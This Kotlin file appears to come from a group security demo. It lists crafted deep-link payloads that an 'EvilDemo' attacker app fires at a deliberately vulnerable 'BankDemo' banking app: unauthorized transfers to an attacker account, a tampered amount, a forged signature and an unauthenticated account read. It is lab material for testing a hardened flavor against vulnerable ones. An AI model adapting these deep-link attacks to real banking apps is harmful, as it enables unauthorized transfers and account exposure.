package com.group6.evildemo

/**
 * The crafted payloads EvilDemo fires at BankDemo. Each has an exact
 * `adb shell am start` equivalent in automation/payloads/payloads.md so
 * teammates can reproduce every case without installing EvilDemo.
 *
 * The attacker does not know BankDemo's hardened HMAC key, so none of these
 * carry a valid `sig`. That is the point: against the hardened flavor they are
 * rejected; against the vulnerable flavors they execute.
 */
object Payloads {

    const val DEST = "A-2001" // attacker-controlled "external" account
    const val VICTIM_VIEW = "A-1001" // victim's primary account (for the read test)

    /** 1. Custom-scheme transfer. Competes for routing on bankdemo://. */
    const val CUSTOM_SCHEME_TRANSFER =
        "bankdemo://transfer?to=$DEST&amount=5000&memo=evil"

    /** 2. HTTPS transfer. Routing depends on the BankDemo flavor under test. */
    const val HTTPS_TRANSFER =
        "https://bankdemo.test/transfer?to=$DEST&amount=5000&memo=evil"

    /** 3. Parameter-tampered transfer: inflated amount, same shape. */
    const val HTTPS_TRANSFER_TAMPERED =
        "https://bankdemo.test/transfer?to=$DEST&amount=50000&memo=evil"

    /** 4. Forged "signed" link: fabricated ts/nonce/sig the attacker cannot compute. */
    const val HTTPS_TRANSFER_FORGED_SIG =
        "https://bankdemo.test/transfer?to=$DEST&amount=5000&memo=evil" +
            "&ts=9999999999&nonce=forged&sig=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef"

    /** 5. Unauthenticated protected read of the victim's account. */
    const val HTTPS_VIEW_VICTIM =
        "https://bankdemo.test/account?id=$VICTIM_VIEW"

    val all: List<Pair<String, String>> = listOf(
        "Custom-scheme transfer" to CUSTOM_SCHEME_TRANSFER,
        "HTTPS transfer" to HTTPS_TRANSFER,
        "HTTPS transfer (tampered amount)" to HTTPS_TRANSFER_TAMPERED,
        "HTTPS transfer (forged signature)" to HTTPS_TRANSFER_FORGED_SIG,
        "HTTPS view victim account" to HTTPS_VIEW_VICTIM,
    )
}
